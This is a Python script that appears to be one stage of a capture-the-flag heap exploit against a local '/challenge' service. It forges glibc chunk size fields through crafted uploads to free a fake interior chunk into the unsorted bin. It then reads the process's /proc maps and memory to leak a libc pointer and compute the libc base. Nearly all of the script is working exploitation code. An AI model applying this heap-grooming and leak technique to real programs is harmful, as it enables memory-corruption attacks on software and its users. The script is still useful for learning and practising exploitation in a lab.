"""Local-only test: free a forged interior chunk into the unsorted bin."""
import os, re, struct
from multibit_probe import setup, Q, wav

def setup_unsorted():
    s=setup()
    heap=s.ptr(2)-0x580
    s.unload(2)
    large=bytearray(b'L'*0x800)
    large[0x3d0:0x3d8]=Q(0x430)
    large[0x3d8:0x3e0]=Q(0x51)
    large[0x428:0x430]=Q(0x51)
    notes=bytearray(b'A'*0x28);notes[0x20:0x28]=Q(0x431)
    s.upload(bytes(large),bytes(notes))
    # Recreate slot 0's 0x80 chunk with a forged 0x270 size.
    s.unload(0)
    notes0=bytearray(b'A'*0x28);notes0[0x20:0x28]=Q(0x271)
    s.upload(b'R'*0x71,bytes(notes0))
    s.unload(0)
    buf=bytearray(b'B'*0x268)
    def put(addr,data):buf[addr-0x2f0:addr-0x2f0+len(data)]=data
    put(0x338,Q(0x51))
    put(0x340,b'a\0')
    put(0x360,Q(heap+0x400))
    put(0x388,Q(0x1a1))
    # RIFF header at heap+0x400; its VIS bit 6 reads heap+0x580.
    put(0x400,wav[:0x130])
    put(0x528,Q(0x51))
    put(0x530,b'a\0')
    put(0x550,Q(heap+0x580))
    s.upload(bytes(buf))
    assert s.ptr(1)==heap+0x400 and s.ptr(2)==heap+0x580
    s.unload(2)
    maps=open(f'/proc/{s.p.pid}/maps').read()
    with open(f'/proc/{s.p.pid}/mem','rb',buffering=0) as mem:
        mem.seek(heap+0x570);data=mem.read(0x30)
    fd=struct.unpack('<Q',data[0x10:0x18])[0]
    libc_base=int(re.search(r'^([0-9a-f]+)-[0-9a-f]+ .* /challenge/lib/libc.so.6$',maps,re.M).group(1),16)
    assert fd-libc_base==0x204b20
    return s,heap,fd,libc_base

if __name__=='__main__':
    s,heap,fd,libc_base=setup_unsorted()
    try:
        print('heap',hex(heap),'fd',hex(fd),'libc base',hex(libc_base),flush=True)
        print('oracle',s.convert(1),flush=True)
    finally:s.close()
